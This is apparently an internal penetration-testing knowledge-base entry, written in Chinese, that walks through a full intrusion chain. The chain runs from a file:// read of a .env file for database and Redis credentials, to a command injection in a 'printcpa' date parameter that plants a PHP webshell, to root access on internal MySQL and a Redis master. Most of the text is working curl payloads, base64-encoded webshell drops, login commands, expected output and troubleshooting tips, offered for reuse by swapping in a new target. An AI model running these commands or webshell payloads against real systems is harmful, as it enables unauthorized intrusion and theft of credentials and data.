# .env 泄露凭据 → 内网 MySQL 5.7/8.0 超管 + Redis master 全链路兑换

> 链条 = 匿名 file:// 任意文件读（拿凭据）→ 未鉴权命令注入（拿执行通道）→ 目标机本地 mysql/redis-cli 兑换 → 双通道回读取证。
> 前置两环的独立条目见 kb 746（file:// 读）/ kb 816（printcpa 命令注入）；本条只讲「凭据兑换与取证」，可直接替换目标参数复用。

## 前置条件

- 有零凭据的本地文件读点，能读 `/<APP_DIR>/.env`（或 config/database.php、.git/config 等）。
- 有零凭据命令执行点，且 **web 根目录可写**（用于落回读文件）；或已有 webshell/phpcmd 会话。
- 目标主机（web 进程所在 host）能路由到内网 3306/6379，且本机存在 `mysql`、`redis-cli` 客户端
  （常见路径 `/usr/bin/mysql`、`/usr/bin/redis-cli`）。
- 约束：凭据只做 1~2 次复用验证，不转字典；全程只读（SHOW/SELECT/INFO），不改数据、不建用户、不导出 PII。

## Step 1 读 .env 取三组凭据（泄露源）

```bash
T=http://<HOST>
curl -g -sS --noproxy '*' \
  "$T/Demo/curlPost?url=file:///home/<APP_DIR>/.env&header[]=X-Test:%20a&data=abc"
```

- `-g` 必须：`header[]` 里的 `[]` 会被 curl 当通配符。
- 有系统代理必须 `--noproxy '*'`，否则读到的是代理的报错页。
- 期望 200 + 明文 INI。实测字段形态：

```ini
[DATABASE]
hostname = 192.168.100.206
database = mm_stat
username = root
password = "<REDACTED>"
hostport = 3306

[PROJECT]
redis_host     = 192.168.100.206
redis_port     = 6379
redis_password = "<REDACTED>"

[newmm]                       ; 第二个业务库实例
newmm_hostname = 192.168.100.198
newmm_username = maomi
newmm_password = "<REDACTED>"
```

判据：`.env` 里出现 `hostname/username/password/hostport` 或 `redis_*` 即为凭据面；
注意 `[xxx]` 段名可能自定义，按「同段内 host/user/pass 成组」抽取，别只 grep database。

## Step 2 建执行 + 回读通道

若已有命令注入点（本例 `GET /Newstatistic/printcpa?date=`，date 被拼进 `exec`）：

```bash
# 2.1 落一个可复用的命令执行 php（payload 先 base64，避开 shell 引号）
PAYLOAD=$(printf '<%sphp system($_POST["cmd"]);?>' '?')   # 即 <?php system($_POST["cmd"]);?>
B64=$(printf '%s' "$PAYLOAD" | base64 -w0)
curl -sS --noproxy '*' \
  "$T/Newstatistic/printcpa?date=2026-11-12%3Becho%20$B64%7Cbase64%20-d%3E/home/<APP_DIR>/public/excel/x.php%3B"

# 2.2 验证通道（判据：uid=1000(nginx) 之类 web 进程身份，而不是空/报错页）
curl -sS --noproxy '*' -d 'cmd=id' "$T/excel/x.php"
```

要点：
- 命令注入点常返回一大段业务 JSON/错误 JSON（本例约 48KB Telegram 错误），**不代表失败**；
  判定要以「落地文件能否被独立 URL 读回」为准。
- 用 base64 传 payload：`;` `$` `"` `<` `>` 会被 shell/框架吞掉。
- 回读目录选 web 可写且可直接访问的（`public/excel/`、`uploads/`、`runtime/`）。

## Step 3 兑换 MySQL 实例 A（root 全实例超管）

```bash
# 3.1 登录 + 权限 + 库清单（口令在目标机本地，经 POST 传入；单引号包住含 <>! 的口令）
curl -sS --noproxy '*' -d 'cmd=/usr/bin/mysql -h192.168.100.206 -uroot -p'"'"'<REDACTED>'"'"' -N -e "select user(),version();show grants for current_user();show databases;"' "$T/excel/x.php"
```

判据（三项齐全才算超管）：

```
root@<db-host>       5.7.44-log
GRANT ALL PRIVILEGES ON *.* TO 'root'@'%' WITH GRANT OPTION
information_schema  <biz_db>  mm_stat  mysql  performance_schema  sys
```

- `root@'%'` ⇒ 任意来源可登（说明凭据不是只对本机生效）。
- `ALL PRIVILEGES ON *.* WITH GRANT OPTION` ⇒ 读写全部库、建用户、授权；叠加 `FILE`/`SUPER`
  （见 kb 745）可 LOAD_FILE / INTO OUTFILE（受 `secure_file_priv` 限制）。

## Step 4 兑换 MySQL 实例 B（业务库最小权限，但仍是整库 ALL）

```bash
curl -sS --noproxy '*' -d 'cmd=/usr/bin/mysql -h192.168.100.198 -umaomi -p'"'"'<REDACTED>'"'"' -N -e "select user(),version();show grants for current_user();show databases;"' "$T/excel/x.php"
```

判据：

```
maomi@<web-host-ip>     8.0.44
GRANT ALL PRIVILEGES ON `newmm`.* TO `maomi`@`<web-host-ip>`
information_schema  newmm  performance_schema
```

- 回显里的来源主机就是 **web 主机内网 IP**，可作为内网拓扑佐证（web 机 ≠ DB 机）。
- 该账号是该库的 ALL，等价「整库读写」，只是不能跨库。

## Step 5 兑换 Redis（master，全量缓存）

```bash
curl -sS --noproxy '*' -d "cmd=REDISCLI_AUTH='<REDACTED>' /usr/bin/redis-cli -h 192.168.100.206 -p 6379 PING; REDISCLI_AUTH='<REDACTED>' /usr/bin/redis-cli -h 192.168.100.206 -p 6379 DBSIZE; REDISCLI_AUTH='<REDACTED>' /usr/bin/redis-cli -h 192.168.100.206 -p 6379 INFO replication" "$T/excel/x.php"
```

判据：

```
PONG
106109                       # DBSIZE，键数
role:master
connected_slaves:0
redis_version:7.2.3
uptime_in_days:124
```

- 用 `REDISCLI_AUTH` 环境变量而不是 `-a`：`-a` 会把口令写进 ps/警告日志。
- `role:master + connected_slaves:0` ⇒ 独立主节点，改动即直接影响线上缓存（只读即可，别写）。
- Redis 7 的 `protected config` 会挡住 `CONFIG SET dir/dbfilename` 落 RDB（见 kb 749），别在落马上浪费时间。

## Step 6 双通道回读（排除命令通道伪造/缓存）

```bash
# 通道 1：上面命令回显本身
# 通道 2：把同样的输出再写一份静态文件，走独立 URL 读
curl -sS --noproxy '*' \
  "$T/Newstatistic/printcpa?date=2026-11-12%3B/usr/bin/mysql%20-h192.168.100.206%20-uroot%20-p'<REDACTED>'%20-N%20-e%20%22select%20user(),version();show%20grants%20for%20current_user();show%20databases;%22%3E/home/<APP_DIR>/public/excel/arx_db.txt%3B"
curl -sS --noproxy '*' "$T/excel/arx_db.txt"
```

两路输出逐字一致 ⇒ 判定成立（排除注入点回包被模板/缓存污染、或 body 是固定错误页）。

## 判定汇总（一句话口径）

| 层 | 判据 | 结论 |
|---|---|---|
| 泄露源 | 匿名 file:// 读 `.env` 返回明文口令 | 凭据泄露成立 |
| 执行通道 | 注入点落 php/txt，独立 URL 回读到 `uid=` | 未鉴权命令执行成立 |
| MySQL A | `root@%` + `ALL ON *.* WITH GRANT OPTION` | 全实例控制权 |
| MySQL B | `maomi@<web_ip>` + `ALL ON newmm.*` | 整库读写 |
| Redis | `PONG` + `role:master` + 键数 | 缓存层控制权 |

## 常见失败原因

- **命令注入了但回读 404**：没写进 web 根，或 openresty 的 docroot 与站点根不同；改落 `public/`、`uploads/`，或用 `ls -l` 先确认目录权限。
- **mysql 报 1130 `Host ... is not allowed`**：说明这条链路没经过 DB 的白名单来源。必须**从 web 主机发起**（本方法天然满足）；若从本机直连得到 1130，不要继续试口令。
- **mysql 报 1045**：口令含 `<` `>` `!` `$` `"`，被 shell 解释；用单引号包裹，或整条命令 base64 后 `bash -c` 执行；也确认是否 `mysql_native_password`。
- **命令根本没执行**：注入参数被框架过滤（如 `date` 做了日期校验）。先用 `;id>` 的纯 ASCII 载荷做基线，成功后再换复杂命令。
- **redis-cli 不存在**：改用 gopher 从 web 侧直打（kb 749），或 `php -r` 用 fsockopen 发 RESP。
- **mysql 客户端不存在**：用 `php -r 'new mysqli(...)'` 或站点自带的 PDO 脚本。
- **注入点返回 40KB+ 错误 JSON**：常见正常现象（业务把 stderr 拼进上报），不要据此判失败。

## 边界与纪律

- 只做读面取证：`select`/`show`/`info`/`dbsize`。不改数据、不建用户、不导 PII、不横向扫其它内网主机端口。
- 口令一律存 `<REDACTED>`，复现时从 `.env` 现取，不写进脚本/命令行历史。
